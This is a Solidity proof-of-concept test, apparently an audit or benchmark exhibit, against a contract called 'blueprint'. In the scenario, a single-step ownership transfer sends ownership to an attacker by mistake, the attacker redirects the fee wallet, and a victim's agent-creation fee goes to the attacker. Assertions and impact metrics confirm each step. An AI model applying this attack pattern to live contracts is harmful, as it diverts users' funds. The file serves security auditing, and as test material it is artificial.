// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9108_L04_r3 is ExhibitHarness {
    function exploit() internal override {
        address attacker = address(0xBEEF);
        address victim = address(0xCAFE);
        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_mistake", 1);
        _impact("cond_admin_action", 1);

        _setupPayment();

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Owner mistakenly transfers ownership to attacker (single-step, no acceptance)
        blueprint.transferOwnership(attacker);

        // Attacker, now owner, redirects fee collection wallet
        vm.prank(attacker);
        blueprint.setFeeCollectionWalletAddress(attacker);

        // Victim creates agent; fee now flows to attacker
        vm.prank(victim);
        blueprint.createAgentWithToken(
            bytes32(uint256(1)), "proposal", address(0), "server", address(mockToken)
        );

        assertEq(mockToken.balanceOf(attacker), 100e18, "attacker should receive redirected fee");
        assertEq(blueprint.owner(), attacker, "attacker should be owner");
        _impact("attacker_gain", 100e18);
        _impact("ownership_takeover", 1);

        // Original owner can no longer call onlyOwner functions
        vm.prank(address(this));
        vm.expectRevert();
        blueprint.setFeeCollectionWalletAddress(address(this));
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }
}
